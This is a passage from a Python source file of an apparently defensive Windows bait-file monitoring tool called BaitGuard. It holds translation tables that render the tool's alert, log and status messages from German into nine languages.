           "Área de transferência", "Verificação rápida do Defender", "Verificação completa do Defender",
           "em quarentena", "quarentena"),
    "pl": ("zgłoszone później (BaitGuard nie działał)", "tylko ostrzeżenie (zweryfikowana aplikacja)",
           "tylko ostrzeżenie (proces systemowy)", "tylko ostrzeżenie (ustawienie)",
           "Eksplorator uruchomiony ponownie (obcy kod usunięty)", "zamrożenie nie powiodło się",
           "ZAMROŻONO", "Internet zablokowany", "ZAKOŃCZONO", "Manipulacja", "przeniesiono/zmieniono nazwę/usunięto",
           "zmieniono uprawnienia/właściciela", "zmieniono/nadpisano", "ZABLOKOWANO, nic nie skradziono", "odczytano",
           "próbuje zamknąć/wstrzymać/zmanipulować BaitGuard", "zmienia/usuwa wiele plików w krótkim czasie",
           "nowy wpis (uruchamia się przy każdym starcie PC)", "gotowe - nic nie znaleziono", "trwa (potrwa kilka minut) ...",
           "sprawdzone nieszkodliwe dostępy", "wykryć w ciągu 7 dni", "wszystko spokojnie", "szczegóły w dzienniku",
           "Raport tygodniowy", "Schowek", "Szybkie skanowanie Defender", "Pełne skanowanie Defender",
           "w kwarantannie", "kwarantanna"),
    "tr": ("geç bildirildi (BaitGuard çalışmıyordu)", "yalnızca uyarı (doğrulanmış uygulama)", "yalnızca uyarı (sistem işlemi)",
           "yalnızca uyarı (ayar)", "Explorer yeniden başlatıldı (yabancı kod kaldırıldı)", "dondurma başarısız",
           "DONDURULDU", "İnternet engellendi", "SONLANDIRILDI", "Kurcalama", "taşındı/yeniden adlandırıldı/silindi",
           "izinler/sahip değiştirildi", "değiştirildi/üzerine yazıldı", "ENGELLENDİ, hiçbir şey çalınmadı", "okundu",
           "BaitGuard'ı kapatmaya/durdurmaya/kurcalamaya çalışıyor", "kısa sürede çok sayıda dosyayı değiştiriyor/siliyor",
           "yeni eklendi (her açılışta başlar)", "bitti - hiçbir şey bulunamadı", "çalışıyor (birkaç dakika sürer) ...",
           "zararsız erişim kontrol edildi", "tespit (7 gün)", "her şey sakin", "ayrıntılar günlükte", "Haftalık özet",
           "Pano", "Defender hızlı tarama", "Defender tam tarama", "karantinada", "karantina"),
    "ru": ("сообщено позже (BaitGuard не работал)", "только предупреждение (проверенное приложение)",
           "только предупреждение (системный процесс)", "только предупреждение (настройка)",
           "Проводник перезапущен (чужой код удалён)", "не удалось заморозить",
           "ЗАМОРОЖЕНО", "интернет заблокирован", "ЗАВЕРШЕНО", "Вмешательство", "перемещено/переименовано/удалено",
           "изменены права/владелец", "изменено/перезаписано", "ЗАБЛОКИРОВАНО, ничего не украдено", "прочитано",
           "пытается завершить/приостановить/изменить BaitGuard", "изменяет/удаляет много файлов за короткое время",
           "добавлено (запускается при каждом старте ПК)", "готово - ничего не найдено", "выполняется (займёт несколько минут) ...",
           "безопасных обращений проверено", "срабатываний за 7 дней", "всё спокойно", "подробности в журнале",
           "Недельный отчёт", "Буфер обмена", "Быстрая проверка Defender", "Полная проверка Defender",
           "в карантине", "карантин"),
}.items()}


ACCESS_I18N = {}  # access sentences per language (same order as the first 8 entries of EN)
for _lang, _texts in {
    "es": ("intentó leer el archivo – Windows lo bloqueó, no se robó nada",
           "intentó modificar el archivo – Windows lo bloqueó, el archivo no ha cambiado",
           "intentó renombrar, mover o eliminar el archivo – Windows lo bloqueó, el archivo no ha cambiado",
           "intentó cambiar los permisos del archivo – Windows lo bloqueó",
           "renombró, movió o eliminó el archivo", "cambió los permisos del archivo", "leyó el archivo", "modificó el archivo"),
    "fr": ("a tenté de lire le fichier – Windows l'a bloqué, rien n'a été volé",
           "a tenté de modifier le fichier – Windows l'a bloqué, le fichier est intact",
           "a tenté de renommer, déplacer ou supprimer le fichier – Windows l'a bloqué, le fichier est intact",
           "a tenté de modifier les droits du fichier – Windows l'a bloqué",
           "a renommé, déplacé ou supprimé le fichier", "a modifié les droits du fichier", "a lu le fichier",
           "a modifié le fichier"),
    "it": ("ha tentato di leggere il file – Windows l'ha bloccato, niente è stato rubato",
           "ha tentato di modificare il file – Windows l'ha bloccato, il file è invariato",
           "ha tentato di rinominare, spostare o eliminare il file – Windows l'ha bloccato, il file è invariato",
           "ha tentato di cambiare i permessi del file – Windows l'ha bloccato",
           "ha rinominato, spostato o eliminato il file", "ha cambiato i permessi del file", "ha letto il file",
           "ha modificato il file"),
    "nl": ("probeerde het bestand te lezen – Windows heeft het geblokkeerd, er is niets gestolen",
           "probeerde het bestand te wijzigen – Windows heeft het geblokkeerd, het bestand is ongewijzigd",
           "probeerde het bestand te hernoemen, verplaatsen of verwijderen – Windows heeft het geblokkeerd, het bestand is ongewijzigd",
           "probeerde de rechten van het bestand te wijzigen – Windows heeft het geblokkeerd",
           "heeft het bestand hernoemd, verplaatst of verwijderd", "heeft de rechten van het bestand gewijzigd",
           "heeft het bestand gelezen", "heeft het bestand gewijzigd"),
    "pt": ("tentou ler o arquivo – o Windows bloqueou, nada foi roubado",
           "tentou alterar o arquivo – o Windows bloqueou, o arquivo não foi alterado",
           "tentou renomear, mover ou excluir o arquivo – o Windows bloqueou, o arquivo não foi alterado",
           "tentou alterar as permissões do arquivo – o Windows bloqueou",
           "renomeou, moveu ou excluiu o arquivo", "alterou as permissões do arquivo", "leu o arquivo", "alterou o arquivo"),
    "pl": ("próbował odczytać plik – Windows to zablokował, nic nie skradziono",
           "próbował zmienić plik – Windows to zablokował, plik jest bez zmian",
           "próbował zmienić nazwę, przenieść lub usunąć plik – Windows to zablokował, plik jest bez zmian",
           "próbował zmienić uprawnienia pliku – Windows to zablokował",
           "zmienił nazwę, przeniósł lub usunął plik", "zmienił uprawnienia pliku", "odczytał plik", "zmienił plik"),
    "tr": ("dosyayı okumaya çalıştı – Windows engelledi, hiçbir şey çalınmadı",
           "dosyayı değiştirmeye çalıştı – Windows engelledi, dosya değişmedi",
           "dosyayı yeniden adlandırmaya, taşımaya veya silmeye çalıştı – Windows engelledi, dosya değişmedi",
           "dosyanın izinlerini değiştirmeye çalıştı – Windows engelledi",
           "dosyayı yeniden adlandırdı, taşıdı veya sildi", "dosyanın izinlerini değiştirdi", "dosyayı okudu",
           "dosyayı değiştirdi"),
    "ru": ("пытался прочитать файл – Windows заблокировал, ничего не украдено",
           "пытался изменить файл – Windows заблокировал, файл не изменён",
           "пытался переименовать, переместить или удалить файл – Windows заблокировал, файл не изменён",
           "пытался изменить права доступа к файлу – Windows заблокировал",
           "переименовал, переместил или удалил файл", "изменил права доступа к файлу", "прочитал файл", "изменил файл"),
}.items():
    ACCESS_I18N[_lang] = dict(zip([de for de, _ in EN[:8]], _texts, strict=True))


# Every other text that can reach the user (events, log lines, results), in all languages.
# {0}, {1} = variable parts (paths, names, numbers); a language may reorder them.
MORE_LANGS = ("en", "es", "fr", "it", "nl", "pt", "pl", "tr", "ru")
MORE_TEXT = [  # (German, en, es, fr, it, nl, pt, pl, tr, ru)
    # ---- baits
    ("Koeder fehlte (verschoben/geloescht) - neu ausgelegt, das Original wird weiter an seiner Datei-ID erkannt",
     "bait was missing (moved/deleted) - planted again, the original is still recognised by its file ID",
     "el cebo faltaba (movido/eliminado) - colocado de nuevo, el original se sigue reconociendo por su ID de archivo",
     "l'appât manquait (déplacé/supprimé) - replacé, l'original reste reconnu par son ID de fichier",
     "l'esca mancava (spostata/eliminata) - riposizionata, l'originale è ancora riconosciuto dal suo ID file",
     "lokbestand ontbrak (verplaatst/verwijderd) - opnieuw geplaatst, het origineel wordt nog herkend aan zijn bestands-ID",
     "a isca estava faltando (movida/excluída) - colocada de novo, a original continua reconhecida pelo ID do arquivo",
     "brakowało przynęty (przeniesiona/usunięta) - umieszczona ponownie, oryginał nadal jest rozpoznawany po ID pliku",
     "yem eksikti (taşındı/silindi) - yeniden yerleştirildi, orijinali dosya kimliğinden tanınmaya devam ediyor",
     "приманка пропала (перемещена/удалена) - размещена заново, оригинал по-прежнему распознаётся по ID файла"),
    ("Koeder fehlte (verschoben/geloescht) - neu ausgelegt", "bait was missing (moved/deleted) - planted again",
     "el cebo faltaba (movido/eliminado) - colocado de nuevo", "l'appât manquait (déplacé/supprimé) - replacé",
     "l'esca mancava (spostata/eliminata) - riposizionata", "lokbestand ontbrak (verplaatst/verwijderd) - opnieuw geplaatst",
     "a isca estava faltando (movida/excluída) - colocada de novo",
     "brakowało przynęty (przeniesiona/usunięta) - umieszczona ponownie", "yem eksikti (taşındı/silindi) - yeniden yerleştirildi",
     "приманка пропала (перемещена/удалена) - размещена заново"),
    ("Koeder-Ordner wurde durch eine Verknuepfung (Junction) ersetzt - Angriff? Koeder wird nicht mehr angefasst",
     "bait folder was replaced by a link (junction) - attack? The bait is no longer touched",
     "la carpeta del cebo fue reemplazada por un enlace (junction) - ¿ataque? El cebo ya no se toca",
     "le dossier de l'appât a été remplacé par un lien (junction) - attaque ? L'appât n'est plus touché",
     "la cartella dell'esca è stata sostituita da un collegamento (junction) - attacco? L'esca non viene più toccata",
     "map van het lokbestand is vervangen door een koppeling (junction) - aanval? Het lokbestand wordt niet meer aangeraakt",
     "a pasta da isca foi substituída por um link (junction) - ataque? A isca não é mais tocada",
     "folder przynęty zastąpiono łączem (junction) - atak? Przynęta nie jest już dotykana",
     "yem klasörü bir bağlantıyla (junction) değiştirildi - saldırı mı? Yeme artık dokunulmuyor",
     "папку приманки заменили ссылкой (junction) - атака? Приманка больше не трогается"),
    ("gehoert jetzt einem echten Programm - Koeder dort entfernt", "now belongs to a real program - bait removed there",
     "ahora pertenece a un programa real - cebo eliminado allí",
     "appartient maintenant à un vrai programme - appât retiré à cet endroit",
     "ora appartiene a un programma reale - esca rimossa da lì", "hoort nu bij een echt programma - lokbestand daar verwijderd",
     "agora pertence a um programa real - isca removida de lá", "należy teraz do prawdziwego programu - przynęta stamtąd usunięta",
     "artık gerçek bir programa ait - oradaki yem kaldırıldı", "теперь принадлежит настоящей программе - приманка оттуда удалена"),
    ("Sperre/Ueberwachung des Koeders war entfernt - wieder gesetzt", "bait lock/auditing was removed - restored",
     "el bloqueo/la supervisión del cebo se había quitado - restablecido",
     "le verrou/la surveillance de l'appât avait été retiré - rétabli",
     "il blocco/monitoraggio dell'esca era stato rimosso - ripristinato",
     "blokkering/bewaking van het lokbestand was verwijderd - opnieuw ingesteld",
     "o bloqueio/monitoramento da isca tinha sido removido - restaurado", "blokadę/monitorowanie przynęty usunięto - przywrócono",
     "yemin kilidi/izlemesi kaldırılmıştı - yeniden ayarlandı", "блокировка/наблюдение приманки было снято - восстановлено"),
    ("Ordner des eigenen Koeders gibt es nicht mehr - Koeder aus der Liste genommen",
     "the folder of your own bait no longer exists - bait removed from the list",
     "la carpeta de tu cebo ya no existe - cebo quitado de la lista",
     "le dossier de votre appât n'existe plus - appât retiré de la liste",
     "la cartella della tua esca non esiste più - esca tolta dall'elenco",
     "map van je eigen lokbestand bestaat niet meer - lokbestand uit de lijst gehaald",
     "a pasta da sua isca não existe mais - isca retirada da lista",
     "folder twojej przynęty już nie istnieje - przynętę usunięto z listy",
     "kendi yeminin klasörü artık yok - yem listeden çıkarıldı", "папки вашей приманки больше нет - приманка убрана из списка"),
    ("Eigener Koeder angelegt: ", "Custom bait created: ", "Cebo propio creado: ", "Appât personnel créé : ",
     "Esca personale creata: ", "Eigen lokbestand aangemaakt: ", "Isca própria criada: ", "Utworzono własną przynętę: ",
     "Kendi yemin oluşturuldu: ", "Создана своя приманка: "),
    ("Koeder vom Benutzer entfernt: ", "Bait removed by the user: ", "Cebo eliminado por el usuario: ",
     "Appât supprimé par l'utilisateur : ", "Esca rimossa dall'utente: ", "Lokbestand door de gebruiker verwijderd: ",
     "Isca removida pelo usuário: ", "Przynęta usunięta przez użytkownika: ", "Yem kullanıcı tarafından kaldırıldı: ",
     "Приманка удалена пользователем: "),
    ("Koeder {0} nicht ausgelegt: ", "Bait {0} not planted: ", "Cebo {0} no colocado: ", "Appât {0} non placé : ",
     "Esca {0} non posizionata: ", "Lokbestand {0} niet geplaatst: ", "Isca {0} não colocada: ",
     "Nie umieszczono przynęty {0}: ", "Yem {0} yerleştirilemedi: ", "Приманка {0} не размещена: "),
    ("Koeder-Aenderung fehlgeschlagen: ", "Bait change failed: ", "Error al cambiar el cebo: ",
     "Échec de la modification de l'appât : ", "Modifica dell'esca non riuscita: ", "Wijziging van lokbestand mislukt: ",
     "Falha ao alterar a isca: ", "Zmiana przynęty nie powiodła się: ", "Yem değişikliği başarısız: ",
     "Не удалось изменить приманку: "),
    ("Test abgebrochen - verdaechtiger Koederpfad: ", "Test cancelled - suspicious bait path: ",
     "Prueba cancelada - ruta de cebo sospechosa: ", "Test annulé - chemin d'appât suspect : ",
     "Test annullato - percorso dell'esca sospetto: ", "Test afgebroken - verdacht pad van lokbestand: ",
     "Teste cancelado - caminho de isca suspeito: ", "Test przerwany - podejrzana ścieżka przynęty: ",
     "Test iptal edildi - şüpheli yem yolu: ", "Тест отменён - подозрительный путь приманки: "),
    ("Gestartet, {0} Koeder", "Started, {0} baits", "Iniciado, {0} cebos", "Démarré, {0} appâts", "Avviato, {0} esche",
     "Gestart, {0} lokbestanden", "Iniciado, {0} iscas", "Uruchomiono, przynęty: {0}", "Başlatıldı, {0} yem",
     "Запущено, приманок: {0}"),
    ("Datenordner gehoerte nicht Administratoren - Inhalt wird verworfen (moegliche Vorab-Manipulation)",
     "Data folder was not owned by Administrators - content discarded (possible prior tampering)",
     "La carpeta de datos no pertenecía a Administradores - se descarta el contenido (posible manipulación previa)",
     "Le dossier de données n'appartenait pas aux Administrateurs - contenu supprimé (manipulation préalable possible)",
     "La cartella dati non apparteneva agli Amministratori - contenuto scartato (possibile manomissione precedente)",
     "Gegevensmap was geen eigendom van Administrators - inhoud verwijderd (mogelijke eerdere manipulatie)",
     "A pasta de dados não pertencia aos Administradores - conteúdo descartado (possível adulteração prévia)",
     "Folder danych nie należał do Administratorów - zawartość odrzucono (możliwa wcześniejsza manipulacja)",
     "Veri klasörü Yöneticiler'e ait değildi - içerik atıldı (önceden kurcalanmış olabilir)",
     "Папка данных не принадлежала администраторам - содержимое удалено (возможна предварительная подмена)"),
    # ---- monitoring and self-check
    ("war ausgeschaltet - wieder eingeschaltet", "was turned off - turned back on", "estaba desactivada - activada de nuevo",
     "était désactivé - réactivé", "era disattivato - riattivato", "was uitgeschakeld - weer ingeschakeld",
     "estava desligada - ligada novamente", "była wyłączona - ponownie włączona", "kapatılmıştı - yeniden açıldı",
     "было выключено - снова включено"),
    ("laeuft nicht - BaitGuard ist blind", "is not running - BaitGuard is blind", "no está en marcha - BaitGuard está ciego",
     "ne fonctionne pas - BaitGuard est aveugle", "non è in esecuzione - BaitGuard è cieco", "draait niet - BaitGuard is blind",
     "não está em execução - o BaitGuard está cego", "nie działa - BaitGuard jest ślepy", "çalışmıyor - BaitGuard kör",
     "не работает - BaitGuard ничего не видит"),
    ("laeuft nicht mehr - Prozess-Ueberwachung ist blind (Angriff?)", "stopped running - process monitoring is blind (attack?)",
     "ya no está en marcha - la supervisión de procesos está ciega (¿ataque?)",
     "ne fonctionne plus - la surveillance des processus est aveugle (attaque ?)",
     "non è più in esecuzione - il monitoraggio dei processi è cieco (attacco?)",
     "draait niet meer - procesbewaking is blind (aanval?)",
     "parou de executar - o monitoramento de processos está cego (ataque?)",
     "przestał działać - monitorowanie procesów jest ślepe (atak?)", "artık çalışmıyor - işlem izleme kör (saldırı mı?)",
     "больше не работает - наблюдение за процессами ослепло (атака?)"),
    ("wurde von aussen geaendert - zurueckgesetzt", "was changed from outside - restored", "fue modificado desde fuera - restablecido",
     "a été modifié de l'extérieur - rétabli", "è stato modificato dall'esterno - ripristinato",
     "is van buitenaf gewijzigd - teruggezet", "foi alterado de fora - restaurado", "został zmieniony z zewnątrz - przywrócono",
     "dışarıdan değiştirildi - geri alındı", "изменён извне - восстановлен"),
    ("Windows-Ereignisprotokoll-Dienst", "Windows Event Log service", "Servicio Registro de eventos de Windows",
     "Service Journal d'événements Windows", "Servizio Registro eventi di Windows", "Windows-gebeurtenislogboekservice",
     "Serviço Log de Eventos do Windows", "Usługa Dziennik zdarzeń systemu Windows", "Windows Olay Günlüğü hizmeti",
     "Служба журнала событий Windows"),
    ("war kurz unterbrochen - neu verbunden", "was briefly interrupted - reconnected", "se interrumpió brevemente - reconectado",
     "a été brièvement interrompue - reconnectée", "è stato interrotto brevemente - riconnesso",
     "was even onderbroken - opnieuw verbonden", "foi interrompido brevemente - reconectado",
     "zostało na chwilę przerwane - połączono ponownie", "kısa süre kesildi - yeniden bağlandı",
     "ненадолго прерывалось - подключено заново"),
    ("war geloescht - wieder eingerichtet", "was deleted - set up again", "había sido eliminado - configurado de nuevo",
     "avait été supprimé - recréé", "era stato eliminato - ricreato", "was verwijderd - opnieuw ingesteld",
     "tinha sido excluído - configurado novamente", "został usunięty - skonfigurowano ponownie", "silinmişti - yeniden kuruldu",
     "был удалён - настроен заново"),
    ("BaitGuard-Autostart", "BaitGuard autostart", "Inicio automático de BaitGuard", "Démarrage automatique de BaitGuard",
     "Avvio automatico di BaitGuard", "BaitGuard-autostart", "Inicialização automática do BaitGuard", "Autostart BaitGuard",
     "BaitGuard otomatik başlatma", "Автозапуск BaitGuard"),
    ("wurde um ca. {0} Uhr unerwartet beendet (abgemeldet? sonst hat es jemand abgeschossen)",
     "was closed unexpectedly at about {0} (signed out? otherwise someone killed it)",
     "se cerró inesperadamente hacia las {0} (¿cerraste sesión? si no, alguien lo finalizó)",
     "a été arrêté de façon inattendue vers {0} (déconnexion ? sinon quelqu'un l'a tué)",
     "è stato chiuso inaspettatamente verso le {0} (disconnessione? altrimenti qualcuno lo ha terminato)",
     "is rond {0} onverwacht afgesloten (afgemeld? anders heeft iemand het beëindigd)",
     "foi fechado inesperadamente por volta das {0} (saiu da sessão? senão alguém o encerrou)",
     "został nieoczekiwanie zamknięty około {0} (wylogowanie? inaczej ktoś go zabił)",
     "{0} civarında beklenmedik şekilde kapandı (oturum mu kapatıldı? değilse biri sonlandırdı)",
     "неожиданно завершился около {0} (выход из системы? иначе его кто-то убил)"),
    ("wurde geaendert (evtl. abgeschaltet)", "was changed (maybe turned off)", "fue modificada (quizá desactivada)",
     "a été modifiée (peut-être désactivée)", "è stata modificata (forse disattivata)", "is gewijzigd (mogelijk uitgeschakeld)",
     "foi alterada (talvez desligada)", "została zmieniona (może wyłączona)", "değiştirildi (kapatılmış olabilir)",
     "изменён (возможно, отключён)"),
    ("wurde geloescht - jemand verwischt Spuren", "was cleared - someone is covering tracks", "fue borrado - alguien está borrando huellas",
     "a été effacé - quelqu'un efface ses traces", "è stato cancellato - qualcuno sta cancellando le tracce",
     "is gewist - iemand wist zijn sporen", "foi apagado - alguém está apagando rastros", "został wyczyszczony - ktoś zaciera ślady",
     "silindi - biri izlerini siliyor", "очищен - кто-то заметает следы"),
    ("Windows-Dateiueberwachung", "Windows file auditing", "Auditoría de archivos de Windows", "Audit des fichiers Windows",
     "Controllo file di Windows", "Windows-bestandscontrole", "Auditoria de arquivos do Windows", "Inspekcja plików Windows",
     "Windows dosya denetimi", "Аудит файлов Windows"),
    ("Windows-Sicherheitsprotokoll", "Windows security log", "Registro de seguridad de Windows", "Journal de sécurité Windows",
     "Registro di sicurezza di Windows", "Windows-beveiligingslogboek", "Log de segurança do Windows", "Dziennik zabezpieczeń Windows",
     "Windows güvenlik günlüğü", "Журнал безопасности Windows"),
    ("Ueberwachung", "Monitoring", "Supervisión", "Surveillance", "Monitoraggio", "Bewaking", "Monitoramento", "Monitorowanie",
     "İzleme", "Мониторинг"),
    ("Ueberwachung fuer {0} nicht moeglich: ", "Monitoring of {0} not possible: ", "No es posible supervisar {0}: ",
     "Surveillance de {0} impossible : ", "Monitoraggio di {0} non possibile: ", "Bewaking van {0} niet mogelijk: ",
     "Não é possível monitorar {0}: ", "Monitorowanie {0} niemożliwe: ", "{0} izlenemiyor: ", "Наблюдение за {0} невозможно: "),
    ("Ueberwachung von {0} nicht entfernt: ", "Monitoring of {0} not removed: ", "Supervisión de {0} no eliminada: ",
     "Surveillance de {0} non retirée : ", "Monitoraggio di {0} non rimosso: ", "Bewaking van {0} niet verwijderd: ",
     "Monitoramento de {0} não removido: ", "Nie usunięto monitorowania {0}: ", "{0} izlemesi kaldırılamadı: ",
     "Наблюдение за {0} не снято: "),
    ("Selbstpruefung fehlgeschlagen: ", "Self-check failed: ", "Error en la autocomprobación: ", "Échec de l'autovérification : ",
     "Autocontrollo non riuscito: ", "Zelfcontrole mislukt: ", "Falha na autoverificação: ", "Samokontrola nie powiodła się: ",
     "Öz denetim başarısız: ", "Ошибка самопроверки: "),
    ("Zusatzpruefung fehlgeschlagen: ", "Additional check failed: ", "Error en la comprobación adicional: ",
     "Échec de la vérification supplémentaire : ", "Controllo aggiuntivo non riuscito: ", "Extra controle mislukt: ",
     "Falha na verificação adicional: ", "Dodatkowe sprawdzanie nie powiodło się: ", "Ek denetim başarısız: ",
     "Ошибка дополнительной проверки: "),
    ("auditpol zuruecksetzen fehlgeschlagen: ", "Resetting auditpol failed: ", "Error al restablecer auditpol: ",
     "Échec de la réinitialisation d'auditpol : ", "Ripristino di auditpol non riuscito: ", "auditpol terugzetten mislukt: ",
     "Falha ao redefinir o auditpol: ", "Nie udało się zresetować auditpol: ", "auditpol sıfırlanamadı: ",
     "Не удалось сбросить auditpol: "),
    ("Fehler beim Nachmelden: ", "Error while reporting missed events: ", "Error al notificar eventos perdidos: ",
     "Erreur lors du signalement des événements manqués : ", "Errore nella segnalazione degli eventi persi: ",
     "Fout bij het melden van gemiste gebeurtenissen: ", "Erro ao notificar eventos perdidos: ",
     "Błąd podczas zgłaszania pominiętych zdarzeń: ", "Kaçırılan olaylar bildirilirken hata: ",
     "Ошибка при передаче пропущенных событий: "),
    ("Nachmelden fehlgeschlagen: ", "Reporting missed events failed: ", "Fallo al notificar eventos perdidos: ",
     "Échec du signalement des événements manqués : ", "Segnalazione degli eventi persi non riuscita: ",
     "Melden van gemiste gebeurtenissen mislukt: ", "Falha ao notificar eventos perdidos: ",
     "Zgłaszanie pominiętych zdarzeń nie powiodło się: ", "Kaçırılan olaylar bildirilemedi: ",
     "Не удалось передать пропущенные события: "),
    ("Fehler im Ereignis-Handler: ", "Error in event handler: ", "Error en el controlador de eventos: ",
     "Erreur dans le gestionnaire d'événements : ", "Errore nel gestore eventi: ", "Fout in gebeurtenisverwerking: ",
     "Erro no manipulador de eventos: ", "Błąd w obsłudze zdarzeń: ", "Olay işleyicisinde hata: ", "Ошибка в обработчике событий: "),
    ("Ereignisse (10 min): ", "Events (10 min): ", "Eventos (10 min): ", "Événements (10 min) : ", "Eventi (10 min): ",
     "Gebeurtenissen (10 min): ", "Eventos (10 min): ", "Zdarzenia (10 min): ", "Olaylar (10 dk): ", "События (10 мин): "),
    ("Haengende/angehaltene Instanz (PID {0}) ersetzt - Schutz uebernimmt diese Instanz",
     "Hung/suspended instance (PID {0}) replaced - this instance takes over protection",
     "Instancia bloqueada/suspendida (PID {0}) reemplazada - esta instancia asume la protección",
     "Instance bloquée/suspendue (PID {0}) remplacée - cette instance prend le relais de la protection",
     "Istanza bloccata/sospesa (PID {0}) sostituita - questa istanza assume la protezione",
     "Vastgelopen/gepauzeerde instantie (PID {0}) vervangen - deze instantie neemt de beveiliging over",
     "Instância travada/suspensa (PID {0}) substituída - esta instância assume a proteção",
     "Zawieszona/wstrzymana instancja (PID {0}) zastąpiona - ta instancja przejmuje ochronę",
     "Takılan/askıya alınan örnek (PID {0}) değiştirildi - korumayı bu örnek devralıyor",
     "Зависший/приостановленный экземпляр (PID {0}) заменён - защиту берёт этот экземпляр"),
    ("Startzeit: Schutz aktiv nach ", "Startup time: protection active after ", "Tiempo de inicio: protección activa tras ",
     "Temps de démarrage : protection active après ", "Tempo di avvio: protezione attiva dopo ",
     "Opstarttijd: bescherming actief na ", "Tempo de inicialização: proteção ativa após ", "Czas startu: ochrona aktywna po ",
     "Başlangıç süresi: koruma etkin, süre ", "Время запуска: защита активна через "),
    (" s, Dashboard bereit nach ", " s, dashboard ready after ", " s, panel listo tras ", " s, tableau de bord prêt après ",
     " s, dashboard pronta dopo ", " s, dashboard klaar na ", " s, painel pronto após ", " s, panel gotowy po ",
     " sn, panel hazır, süre ", " с, панель готова через "),
    # ---- event and report words
    ("Info", "Info", "Info", "Info", "Info", "Info", "Info", "Info", "Bilgi", "Инфо"),
    ("INFO", "INFO", "INFO", "INFO", "INFO", "INFO", "INFO", "INFO", "BİLGİ", "ИНФО"),
    ("MANIPULATION", "TAMPERING", "MANIPULACIÓN", "MANIPULATION", "MANOMISSIONE", "MANIPULATIE", "ADULTERAÇÃO",
     "MANIPULACJA", "KURCALAMA", "ВМЕШАТЕЛЬСТВО"),
    (") hat ", "): ", "): ", ") : ", "): ", "): ", "): ", "): ", "): ", "): "),
    (" - Reaktion ", " - reaction ", " - reacción ", " - réaction ", " - reazione ", " - reactie ", " - reação ",
     " - reakcja ", " - tepki ", " - реакция "),
    (" (immer erlaubt)", " (always allowed)", " (siempre permitido)", " (toujours autorisé)", " (sempre consentito)",
     " (altijd toegestaan)", " (sempre permitido)", " (zawsze dozwolone)", " (her zaman izinli)", " (всегда разрешено)"),
    (" + Starter eingefroren: ", " + launcher frozen: ", " + lanzador congelado: ", " + lanceur gelé : ",
     " + programma di avvio congelato: ", " + startprogramma bevroren: ", " + iniciador congelado: ",
     " + program uruchamiający zamrożony: ", " + başlatıcı donduruldu: ", " + запускающий процесс заморожен: "),
    (" + Starter beendet: ", " + launcher killed: ", " + lanzador finalizado: ", " + lanceur arrêté : ",
     " + programma di avvio terminato: ", " + startprogramma beëindigd: ", " + iniciador encerrado: ",
     " + program uruchamiający zakończony: ", " + başlatıcı sonlandırıldı: ", " + запускающий процесс завершён: "),
    ("Starter von PID {0} mit eingefroren: ", "Launcher of PID {0} frozen too: ", "Lanzador del PID {0} también congelado: ",
     "Lanceur du PID {0} gelé aussi : ", "Programma di avvio del PID {0} congelato anch'esso: ",
     "Startprogramma van PID {0} ook bevroren: ", "Iniciador do PID {0} também congelado: ",
     "Program uruchamiający PID {0} również zamrożony: ", "PID {0} başlatıcısı da donduruldu: ",
     "Запускающий процесс PID {0} тоже заморожен: "),
    ("Programm war schon beendet", "program had already exited", "el programa ya había terminado",
     "le programme s'était déjà arrêté", "il programma era già terminato", "programma was al afgesloten",
     "o programa já tinha encerrado", "program już się zakończył", "program zaten kapanmıştı", "программа уже завершилась"),
    ("Zugriff verweigert", "Access denied", "Acceso denegado", "Accès refusé", "Accesso negato", "Toegang geweigerd",
     "Acesso negado", "Odmowa dostępu", "Erişim reddedildi", "Доступ запрещён"),
    ("wurde von aussen wieder aufgetaut - sofort beendet", "was resumed from outside - killed at once",
     "fue reanudado desde fuera - finalizado de inmediato", "a été dégelé de l'extérieur - arrêté immédiatement",
     "è stato scongelato dall'esterno - terminato subito", "is van buitenaf weer ontdooid - direct beëindigd",
     "foi descongelado de fora - encerrado na hora", "został odmrożony z zewnątrz - natychmiast zakończony",
     "dışarıdan çözüldü - hemen sonlandırıldı", "был разморожен извне - сразу завершён"),
    ("Verdaechtiger Befehl aus Ausfuehren-Dialog/Explorer (ClickFix?)", "Suspicious command from Run dialog/Explorer (ClickFix?)",
     "Comando sospechoso desde el cuadro Ejecutar/Explorer (¿ClickFix?)",
     "Commande suspecte depuis la boîte Exécuter/l'Explorateur (ClickFix ?)",
     "Comando sospetto dalla finestra Esegui/Esplora file (ClickFix?)",
     "Verdachte opdracht uit dialoogvenster Uitvoeren/Verkenner (ClickFix?)",
     "Comando suspeito da caixa Executar/Explorador (ClickFix?)", "Podejrzane polecenie z okna Uruchom/Eksploratora (ClickFix?)",
     "Çalıştır iletişim kutusundan/Gezgin'den şüpheli komut (ClickFix?)",
     "Подозрительная команда из окна «Выполнить»/Проводника (ClickFix?)"),
    ("liest echte Passwoerter/Cookies von", "reads real passwords/cookies of", "lee contraseñas/cookies reales de",
     "lit de vrais mots de passe/cookies de", "legge password/cookie reali di", "leest echte wachtwoorden/cookies van",
     "lê senhas/cookies reais de", "odczytuje prawdziwe hasła/ciasteczka z", "gerçek parolaları/çerezleri okuyor:",
     "читает настоящие пароли/cookie из"),
    (" - NICHT eingefroren (Skript-Programm). Warst du es nicht: Programm beenden und PC scannen",
     " - NOT frozen (script program). If it wasn't you: kill the program and scan your PC",
     " - NO congelado (programa de script). Si no fuiste tú: cierra el programa y analiza el PC",
     " - PAS gelé (programme de script). Si ce n'était pas vous : arrêtez le programme et analysez le PC",
     " - NON congelato (programma di script). Se non sei stato tu: chiudi il programma e scansiona il PC",
     " - NIET bevroren (scriptprogramma). Was jij het niet: programma beëindigen en pc scannen",
     " - NÃO congelado (programa de script). Se não foi você: encerre o programa e verifique o PC",
     " - NIE zamrożono (program skryptowy). Jeśli to nie ty: zamknij program i przeskanuj PC",
     " - DONDURULMADI (betik programı). Sen değilsen: programı kapat ve bilgisayarı tara",
     " - НЕ заморожено (программа-сценарий). Если это не вы: завершите программу и проверьте ПК"),
    (" liest {0} (erlaubt)", " reads {0} (allowed)", " lee {0} (permitido)", " lit {0} (autorisé)", " legge {0} (consentito)",
     " leest {0} (toegestaan)", " lê {0} (permitido)", " odczytuje {0} (dozwolone)", " {0} okuyor (izinli)",
     " читает {0} (разрешено)"),
    (" liest die Festplatte roh (", " reads the disk directly (", " lee el disco en bruto (", " lit le disque en accès brut (",
     " legge il disco in modo diretto (", " leest de schijf rechtstreeks (", " lê o disco diretamente (",
     " odczytuje dysk bezpośrednio (", " diski doğrudan okuyor (", " читает диск напрямую ("),
    ("kontaktiert ", "contacts ", "contacta con ", "contacte ", "contatta ", "maakt contact met ", "contata ", "łączy się z ",
     "şuna bağlanıyor: ", "обращается к "),
